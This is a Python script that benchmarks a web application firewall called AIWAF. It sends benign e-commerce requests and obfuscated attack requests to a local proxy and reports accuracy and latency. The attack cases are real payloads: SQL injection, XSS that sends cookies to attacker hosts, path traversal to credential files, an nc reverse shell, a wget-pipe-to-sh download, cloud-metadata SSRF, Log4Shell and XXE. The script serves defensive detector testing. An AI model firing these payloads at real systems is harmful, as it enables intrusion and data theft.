"""
AIWAF Phase 9: Automated Security Audit & Evasion Benchmark
Fires advanced obfuscated exploits against an e-commerce API context.
"""

from __future__ import annotations

import argparse
import json
import statistics
import time
from typing import Any, Dict, List

import httpx

TEST_SUITE: List[Dict[str, Any]] = [
    # --- 1. BENIGN E-COMMERCE CONTROLS (Should Pass -> 200/404/allowed) ---
    {
        "id": "BENIGN_01",
        "name": "Standard Storefront Browsing",
        "method": "GET",
        "path": "/products?category=electronics&sort=price_asc&page=2",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"},
        "is_attack": False,
    },
    {
        "id": "BENIGN_02",
        "name": "E-Commerce Search with Quotes and Apostrophes",
        "method": "GET",
        "path": "/search?q=men's+leather+jacket+size+42",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"},
        "is_attack": False,
    },
    {
        "id": "BENIGN_03",
        "name": "Cart Item Addition (JSON)",
        "method": "POST",
        "path": "/cart/items",
        "body": json.dumps({"product_id": 98421, "quantity": 2, "color": "Navy Blue", "sku": "SHIRT-NVY-XL"}),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": False,
    },
    {
        "id": "BENIGN_04",
        "name": "Order Checkout with Delivery Notes",
        "method": "POST",
        "path": "/checkout",
        "body": json.dumps({
            "order_id": "ORD-2026-9921",
            "notes": "Leave at front gate; please ring bell if rain occurs.",
            "payment_method": "credit_card",
            "total_cents": 12900
        }),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": False,
    },
    {
        "id": "BENIGN_05",
        "name": "Customer Product Review with Markdown",
        "method": "POST",
        "path": "/products/104/reviews",
        "body": json.dumps({"rating": 5, "comment": "Great camera! Lens sharpness > 90% expected. 5/5 stars."}),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": False,
    },
    {
        "id": "BENIGN_06",
        "name": "Coupon Code Application",
        "method": "POST",
        "path": "/cart/apply-coupon",
        "body": json.dumps({"code": "SUMMER_SALE_2026_DISCOUNT"}),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": False,
    },

    # --- 2. HIGH-EVASION SQL INJECTION (Should Block -> 403) ---
    {
        "id": "SQLI_01",
        "name": "Obfuscated Comment-Splitting Union Injection",
        "method": "GET",
        "path": "/products?category=1'/**/UnIoN/**/SeLeCt/**/null,concat(username,0x3a,password)/**/from/**/admin_users--",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "SQLI_02",
        "name": "Double URL-Encoded Boolean Bypass in E-Commerce Filter",
        "method": "GET",
        "path": "/products?brand=%2527%2520OR%25201%253D1%2520--%2520",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "SQLI_03",
        "name": "Time-Based Blind Heavy Query in Order Tracking",
        "method": "GET",
        "path": "/api/v2/orders/1209?id=1209'+AND+(SELECT+*+FROM+(SELECT(SLEEP(5)))a)--+",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "SQLI_04",
        "name": "Nested JSON Error-Based ExtractValue Exploit",
        "method": "POST",
        "path": "/api/account/profile",
        "body": json.dumps({"username": "admin", "bio": "test' AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))#"}),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "SQLI_05",
        "name": "Stacked Queries Drop Orders Table",
        "method": "POST",
        "path": "/admin/reports",
        "body": json.dumps({"report_date": "2026-08-16'; DROP TABLE customer_orders;--"}),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },

    # --- 3. OBFUSCATED & POLYGLOT XSS (Should Block -> 403) ---
    {
        "id": "XSS_01",
        "name": "Polyglot SVG OnError XSS in Search Query",
        "method": "GET",
        "path": "/search?q=%22%3E%3Csvg/onload=fetch(`http://attacker.com?c=`%2Bdocument.cookie)%3E",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "XSS_02",
        "name": "Mixed-Case JavaScript Protocol in Avatar URL",
        "method": "POST",
        "path": "/api/users/avatar",
        "body": json.dumps({"avatar_url": "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert(document.domain))//%0D%0A%0d%0a"}),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "XSS_03",
        "name": "Null-Byte Obfuscated Script Tag in Review Comment",
        "method": "POST",
        "path": "/products/88/reviews",
        "body": json.dumps({"comment": "<scr\x00ipt>window.location='https://evil.corp/steal?'+document.cookie</script>"}),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "XSS_04",
        "name": "DOM-Based Base64 Decoded Eval Injection",
        "method": "GET",
        "path": "/store?theme=light&callback=eval(atob('YWxlcnQoJ1hTUycp'))",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },

    # --- 4. PATH TRAVERSAL & ARBITRARY FILE READ (Should Block -> 403) ---
    {
        "id": "PATH_01",
        "name": "Double URL-Encoded Path Traversal for /etc/passwd",
        "method": "GET",
        "path": "/static/invoices?file=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "PATH_02",
        "name": "Nested Bypass Path Traversal to Read App Config",
        "method": "GET",
        "path": "/download?report=....//....//....//app/.env",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "PATH_03",
        "name": "Windows NTLM / OS File Traversal (UNC)",
        "method": "GET",
        "path": "/media/receipt?template=..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },

    # --- 5. COMMAND INJECTION & RCE (Should Block -> 403) ---
    {
        "id": "RCE_01",
        "name": "IFS Shell Variable Evasion in Coupon Validation",
        "method": "POST",
        "path": "/api/v1/discounts/check",
        "body": json.dumps({"coupon": "SUMMER;cat$IFS/etc/shadow"}),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "RCE_02",
        "name": "Reverse Shell Pipe via Invoice Generation",
        "method": "POST",
        "path": "/admin/invoices/generate",
        "body": json.dumps({"format": "pdf", "order_id": "1002 | nc 10.0.0.1 4444 -e /bin/bash"}),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "RCE_03",
        "name": "Subshell Execution Injection via Wget",
        "method": "GET",
        "path": "/api/export?format=csv&source=$(wget+https://attacker.io/rootkit.sh+-O-+|+sh)",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },

    # --- 6. SSRF & CLOUD METADATA EXFILTRATION (Should Block -> 403) ---
    {
        "id": "SSRF_01",
        "name": "AWS EC2 IMDSv1 Metadata Theft in Webhook URL",
        "method": "POST",
        "path": "/api/integrations/webhook",
        "body": json.dumps({"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "SSRF_02",
        "name": "Decimal-Encoded IP Loopback SSRF (0x7f000001)",
        "method": "GET",
        "path": "/proxy/image?fetch_url=http://2130706433/admin/debug",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },
    {
        "id": "SSRF_03",
        "name": "Gopher Protocol Internal Redis Exploit",
        "method": "POST",
        "path": "/api/fetch-partner-feed",
        "body": json.dumps({"feed": "gopher://127.0.0.1:6379/_SET%20key%20pwned"}),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },

    # --- 7. ZERO-DAY JNDI / LOG4SHELL (Should Block -> 403) ---
    {
        "id": "LOG4J_01",
        "name": "Nested Obfuscated Log4Shell in User-Agent Header",
        "method": "GET",
        "path": "/store",
        "body": None,
        "headers": {"User-Agent": "${${lower:j}${lower:n}${lower:d}${lower:i}:${lower:l}${lower:d}ap://log4j.evil.net:1389/Exploit}"},
        "is_attack": True,
    },
    {
        "id": "LOG4J_02",
        "name": "Log4Shell Vector in Order Customer Name",
        "method": "POST",
        "path": "/checkout",
        "body": json.dumps({"customer_name": "${jndi:dns://ldap.threat.io/payload}"}),
        "headers": {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },

    # --- 8. XXE & EXTERNAL ENTITY INJECTION (Should Block -> 403) ---
    {
        "id": "XXE_01",
        "name": "XML Document Type Entity Injection in Cart Import",
        "method": "POST",
        "path": "/cart/import-xml",
        "body": """<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % ext SYSTEM "http://attacker.com/evil.dtd">%ext;]><root><item>1</item></root>""",
        "headers": {"Content-Type": "application/xml", "User-Agent": "Mozilla/5.0"},
        "is_attack": True,
    },

    # --- 9. RECONNAISSANCE SCANNER SIGNATURES (Should Block -> 403) ---
    {
        "id": "SCANNER_01",
        "name": "Nuclei Vulnerability Scanner Probe",
        "method": "GET",
        "path": "/.git/config",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.0 (compatible; nuclei/v2.9.1; +https://projectdiscovery.io)"},
        "is_attack": True,
    },
    {
        "id": "SCANNER_02",
        "name": "Nikto Web App Scanner Probing Sensitive Configs",
        "method": "GET",
        "path": "/admin/config.php.bak",
        "body": None,
        "headers": {"User-Agent": "Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:Port Check)"},
        "is_attack": True,
    },
]


def unban_client_ip(proxy_url: str, client_ip: str = "127.0.0.1"):
    try:
        httpx.delete(f"{proxy_url}/waf/unban/{client_ip}", timeout=3.0)
    except Exception:
        pass


def run_benchmark(proxy_url: str = "http://127.0.0.1:8000"):
    print("\n" + "=" * 70)
    print("  AIWAF Security Audit & Hardened Evasion Benchmark")
    print(f"  Target Gateway : {proxy_url}")
    print(f"  Total Test Cases: {len(TEST_SUITE)}")
    print("=" * 70 + "\n")

    results = []
    latencies = []

    # Reset logs & unban before starting
    try:
        httpx.get(f"{proxy_url}/waf/reset", timeout=3.0)
    except Exception:
        pass
    unban_client_ip(proxy_url)

    tp = fp = tn = fn = 0

    print(f"{'ID':<12} | {'Category / Name':<44} | {'Expected':<8} | {'Actual':<8} | {'Latency':<7} | {'Verdict'}")
    print("-" * 100)

    for tc in TEST_SUITE:
        unban_client_ip(proxy_url)
        t0 = time.perf_counter()
        status_code = None
        blocked = False
        error_msg = ""

        try:
            with httpx.Client(timeout=10.0) as client:
                req_kwargs = {"headers": tc["headers"]}
                if tc["body"]:
                    req_kwargs["content"] = tc["body"]

                resp = client.request(
                    method=tc["method"],
                    url=f"{proxy_url}{tc['path']}",
                    **req_kwargs
                )
                status_code = resp.status_code
                blocked = (status_code == 403)
        except Exception as e:
            error_msg = str(e)
            status_code = 502

        latency_ms = (time.perf_counter() - t0) * 1000
        latencies.append(latency_ms)

        expected_block = tc["is_attack"]

        if expected_block and blocked:
            tp += 1
            verdict = "PASS (Blocked Attack)"
            v_color = "\033[92m"
        elif not expected_block and not blocked:
            tn += 1
            verdict = "PASS (Allowed Benign)"
            v_color = "\033[92m"
        elif not expected_block and blocked:
            fp += 1
            verdict = "FAIL (False Positive)"
            v_color = "\033[91m"
        else:
            fn += 1
            verdict = "FAIL (False Negative - Bypassed!)"
            v_color = "\033[91m"

        r_str = f"{v_color}{verdict}\033[0m"
        exp_str = "BLOCK" if expected_block else "ALLOW"
        act_str = "BLOCKED" if blocked else "ALLOWED"
        print(f"{tc['id']:<12} | {tc['name'][:44]:<44} | {exp_str:<8} | {act_str:<8} | {latency_ms:>5.1f}ms | {r_str}")

        results.append({
            "id": tc["id"],
            "name": tc["name"],
            "expected_block": expected_block,
            "actual_blocked": blocked,
            "status_code": status_code,
            "latency_ms": round(latency_ms, 2),
        })

    # --- METRIC CALCULATIONS ---
    total = len(TEST_SUITE)
    accuracy = (tp + tn) / total if total else 0.0
    precision = tp / (tp + fp) if (tp + fp) else 0.0
    recall = tp / (tp + fn) if (tp + fn) else 0.0
    f1 = 2 * (precision * recall) / (precision + recall) if (precision + recall) else 0.0
    fpr = fp / (fp + tn) if (fp + tn) else 0.0
    fnr = fn / (fn + tp) if (fn + tp) else 0.0

    p50 = statistics.median(latencies)
    p95 = sorted(latencies)[int(0.95 * len(latencies))]
    p99 = sorted(latencies)[int(0.99 * len(latencies))]

    print("\n" + "=" * 70)
    print("  AIWAF BENCHMARK SCORECARD")
    print("=" * 70)
    print(f"  Total Test Cases    : {total}")
    print(f"  True Positives (TP) : {tp:<6} (Attacks Correctly Blocked)")
    print(f"  True Negatives (TN) : {tn:<6} (Benign Correctly Allowed)")
    print(f"  False Positives (FP): {fp:<6} (Benign Incorrectly Blocked)")
    print(f"  False Negatives (FN): {fn:<6} (Attacks that Bypassed WAF)")
    print("-" * 70)
    print(f"  Accuracy            : {accuracy * 100:.2f}%")
    print(f"  Precision           : {precision * 100:.2f}%")
    print(f"  Recall (Catch Rate) : {recall * 100:.2f}%")
    print(f"  F1-Score            : {f1 * 100:.2f}%")
    print(f"  False Positive Rate : {fpr * 100:.2f}%")
    print(f"  False Negative Rate : {fnr * 100:.2f}%")
    print("-" * 70)
    print(f"  Latency (P50 Median): {p50:.2f} ms")
    print(f"  Latency (P95)       : {p95:.2f} ms")
    print(f"  Latency (P99)       : {p99:.2f} ms")
    print("=" * 70 + "\n")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="AIWAF Phase 9 Benchmark Suite")
    parser.add_argument("--proxy-url", type=str, default="http://127.0.0.1:8000", help="AIWAF reverse proxy URL")
    args = parser.parse_args()

    run_benchmark(proxy_url=args.proxy_url)